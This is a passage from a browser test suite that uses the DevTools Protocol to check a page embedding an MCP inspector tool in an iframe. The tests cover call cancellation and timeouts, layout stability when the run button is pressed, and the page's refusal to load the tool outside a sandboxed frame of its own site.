					headers: { 'content-type': 'application/json' },
					body: JSON.stringify({ jsonrpc: '2.0', id: 'by-hand', method: 'tools/call', params: { name: 'studio_open', arguments: { asset_id: 'a1' } } })
				}).catch(() => {})
				globalThis.cancelByHand = () => cancel.abort()
			})()`,
				frame
			)
			await until('the call made by hand', async () => openings() > asked)
			await run('cancelByHand()', frame)
			await until('the request given up too', async () => givenUp() > ended)
			answer()
			site.gate.hold = () => undefined
			// Longer than the time the page gives to the server.
			await wait(PATIENCE + 1000)
			assert.equal(await run(`document.getElementById('studio').hidden`), true)
			assert.match(
				await run(`document.getElementById('status').textContent`),
				/tools read from the server/
			)
			await openStudio()
			await until('the studio, at the next call', () =>
				run(`!document.getElementById('studio').hidden`)
			)
		}
	)

	await t.test(
		'leaving a field moves nothing: the first press of the button makes the call',
		async () => {
			const pane = `document.querySelector('.mcpi-pane[data-item="studio_open"]')`
			const mouse = (type, { x, y }) =>
				send(
					'Input.dispatchMouseEvent',
					{ type, x, y, button: 'left', clickCount: 1 },
					sessionId
				)
			/** Where the mouse finds an element of the frame in the page: its middle, or just above its lower edge. */
			const place = async (selector, low = false) => {
				const at = await run(
					`(() => {
						const box = ${pane}.querySelector(${JSON.stringify(selector)}).getBoundingClientRect()
						return { x: box.x + box.width / 2, y: ${low} ? box.bottom - 4 : box.y + box.height / 2 }
					})()`,
					frame
				)
				const around = await run(
					`(() => { const { x, y } = document.getElementById('frame').getBoundingClientRect(); return { x, y } })()`
				)
				return { x: at.x + around.x, y: at.y + around.y }
			}
			const top = () =>
				run(`${pane}.querySelector('.mcpi-run').getBoundingClientRect().top`, frame)
			// The studio opened in a tab of its own: the mouse only works in the page that is in front.
			await send('Page.bringToFront', {}, sessionId)
			const moved = []
			for (const scheme of ['dark', 'light'])
				for (const width of [1280, 380])
					for (const [field, value] of [
						['settings', '{"light":"sunset"}'],
						['version', '2']
					]) {
						const where = `${field}, ${scheme}, ${width} pixels`
						await send(
							'Emulation.setDeviceMetricsOverride',
							{ width, height: 1200, deviceScaleFactor: 1, mobile: false },
							sessionId
						)
						frame = await connect()
						for (const session of new Set([sessionId, frame.sessionId ?? sessionId]))
							await send(
								'Emulation.setEmulatedMedia',
								{ features: [{ name: 'prefers-color-scheme', value: scheme }] },
								session
							)
						await until(where, () =>
							run(`matchMedia('(prefers-color-scheme: ${scheme})').matches`, frame)
						)
						await run(
							`[...document.querySelectorAll('.mcpi-pick')].find((pick) => pick.textContent === 'studio_open').click()`,
							frame
						)
						await until('the sheet of studio_open', () =>
							run(`Boolean(${pane}?.querySelector('.mcpi-run'))`, frame)
						)
						// Every field is in view, and there is room below the button: nothing else can hold it in place.
						await run(
							`(() => {
								for (const more of ${pane}.querySelectorAll('details')) more.open = true
								const asset = ${pane}.querySelector('[data-field="asset_id"]')
								asset.value = 'a1'
								asset.dispatchEvent(new Event('input', { bubbles: true }))
								const room = document.createElement('div')
								room.style.height = '1500px'
								${pane}.append(room)
								${pane}.querySelector('[data-field="${field}"]').scrollIntoView({ block: 'center' })
							})()`,
							frame
						)
						await wait(200)
						const input = await place(`[data-field="${field}"]`)
						await mouse('mousePressed', input)
						await mouse('mouseReleased', input)
						await until(`the focus on ${where}`, () =>
							run(`document.activeElement?.dataset.field === '${field}'`, frame)
						)
						await send(
							'Input.insertText',
							{ text: value },
							frame.sessionId ?? sessionId
						)
						assert.equal(await run(`document.activeElement.value`, frame), value, where)
						await run(
							`${pane}.querySelector('.mcpi-run').scrollIntoView({ block: 'center' })`,
							frame
						)
						await wait(200)

						const calls = openings()
						const before = await top()
						// Its lower edge: the smallest move takes it away from the mouse.
						const button = await place('.mcpi-run', true)
						await mouse('mouseMoved', button)
						await mouse('mousePressed', button)
						const pressed = await top()
						await mouse('mouseReleased', button)
						await wait(700)
						moved.push({
							where,
							by: Math.round(pressed - before),
							calls: openings() - calls
						})
						// The help is there without the focus, and what the tool hides stays hidden.
						const seen = await run(
							`(() => {
								const shown = (hint) => hint.getClientRects().length > 0
								const hints = [...document.querySelectorAll('.mcpi-field .mcpi-hint')]
								return {
									help: shown(${pane}.querySelector('[data-field="${field}"]').parentElement.querySelector('.mcpi-hint')),
									hidden: [...document.querySelectorAll('[hidden]')].filter(shown).length,
									wide: document.documentElement.scrollWidth - innerWidth,
									hints: hints.length
								}
							})()`,
							frame
						)
						moved.at(-1).seen = seen
					}
			await send('Emulation.setEmulatedMedia', { features: [] }, sessionId)
			await send(
				'Emulation.setDeviceMetricsOverride',
				{ width: 1280, height: 900, deviceScaleFactor: 1, mobile: false },
				sessionId
			)
			for (const { where, by, calls, seen } of moved) {
				t.diagnostic(`${where}: ${by} px, ${calls} call(s)`)
				assert.deepEqual({ by, calls }, { by: 0, calls: 1 }, where)
				assert.ok(seen.help && seen.hints > 1, `${where}: the help is gone`)
				assert.equal(seen.hidden, 0, `${where}: something hidden is shown`)
				assert.ok(seen.wide <= 0, `${where}: the sheet is too wide`)
			}
		}
	)

	await t.test(
		'frame.html outside of a closed frame: the third-party tool is not even loaded',
		async () => {
			// In a frame of the page that is not closed: it has the origin of the site.
			const framed = await run(`new Promise((resolve) => {
			const open = document.createElement('iframe')
			open.onload = () => resolve({
				state: open.contentDocument.documentElement.dataset.gfx,
				tool: Boolean(open.contentWindow.customElements.get('mcp-inspector')),
				scripts: open.contentDocument.querySelectorAll('script:not([type])').length
			})
			open.src = 'frame.html'
			document.body.append(open)
		})`)
			assert.deepEqual(framed, { state: 'refused', tool: false, scripts: 2 })
			// In a closed frame, drawn by a page of another site: the bridge reads who drew it, and says nothing.
			// The same frame drawn by the site itself says it is ready: the trial can hear it.
			const drawn = `new Promise((resolve) => {
				const closed = document.createElement('iframe')
				closed.setAttribute('sandbox', 'allow-scripts')
				addEventListener('message', (event) => {
					if (event.source === closed.contentWindow && event.data?.type === 'gfx:ready') resolve('ready')
				})
				closed.onload = () => setTimeout(() => resolve('silent'), 2000)
				closed.src = ${JSON.stringify(`${site.origin}/frame.html`)}
				document.body.append(closed)
			})`
			assert.equal(await run(drawn), 'ready')
			const { targetId } = await send('Target.createTarget', { url: `${site.studio}/` })
			const other = await send('Target.attachToTarget', { targetId, flatten: true })
			const elsewhere = async (expression) => {
				const { result, exceptionDetails } = await send(
					'Runtime.evaluate',
					{ expression, awaitPromise: true, returnByValue: true },
					other.sessionId
				)
				if (exceptionDetails) throw new Error(exceptionDetails.text)
				return result.value
			}
			await until('the page of another site', () =>
				elsewhere(
					`document.readyState === 'complete' && location.origin === ${JSON.stringify(site.studio)}`
				)
			)
			assert.equal(await elsewhere(drawn), 'silent')
			await send('Target.closeTarget', { targetId })
			// Opened by itself, as someone who types its address.
			await send('Page.navigate', { url: `${site.origin}/frame.html` }, sessionId)
			const alone = await until(
				'frame.html by itself',
				() =>
					run(`document.readyState === 'complete' && location.pathname === '/frame.html' && {
					state: document.documentElement.dataset.gfx,
					tool: Boolean(customElements.get('mcp-inspector')),
					scripts: document.querySelectorAll('script:not([type])').length
				}`),
				Boolean
			)
			assert.deepEqual(alone, { state: 'refused', tool: false, scripts: 2 })
		}
	)

	await t.test(
		'with the time the page really gives, the page gives up before the third-party tool does',
		async () => {
			// The page as it is delivered: the tool has a time of its own, and the one that ends first is the one that speaks.
			folder = temporaryFolder('gfx-real-')
			t.after(() => rmSync(folder, { recursive: true, force: true }))
			build({ ...place, out: folder })
			await send('Page.navigate', { url: `${site.origin}/index.html?lang=en` }, sessionId)
			await until('the page', () => run(`document.getElementById('status')?.textContent`))
			frame = await connect()
			let answer = () => {}
			site.gate.hold = (body) =>
				isOpening(body) ? new Promise((resolve) => (answer = resolve)) : undefined
			const pane = await openStudio()
			const seconds = settingsOf().timeout / 1000
			const said = new RegExp(`did not answer within ${seconds} seconds`)
			await until('the call under way', () =>
				run(`${pane}.querySelector('.mcpi-run').disabled`, frame)
			)
			await until(
				'the button again',
				() => run(`!${pane}.querySelector('.mcpi-run').disabled`, frame),
				Boolean,
				seconds + 30
			)
			answer()
			site.gate.hold = () => undefined
			assert.match(await run(`document.getElementById('status').textContent`), said)
			assert.match(await run(`${pane}.querySelector('.mcpi-res').textContent`, frame), said)
		}
	)
})
